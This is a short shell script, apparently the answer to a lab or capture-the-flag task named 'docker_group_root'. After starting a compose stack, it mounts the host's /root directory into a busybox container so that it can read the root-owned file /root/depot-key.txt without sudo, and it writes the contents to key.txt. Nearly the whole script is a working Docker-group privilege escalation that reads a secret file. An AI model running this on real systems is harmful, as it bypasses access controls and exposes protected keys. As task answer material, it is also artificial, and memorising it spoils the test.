docker compose up -d --build --wait --quiet-pull >/dev/null 2>&1
printf '# TODO (task docker_group_root): the contents of /root/depot-key.txt on this machine, read without sudo, on the line below.\n' > key.txt
docker run --rm -v /root:/x busybox:1.37 cat /x/depot-key.txt >> key.txt
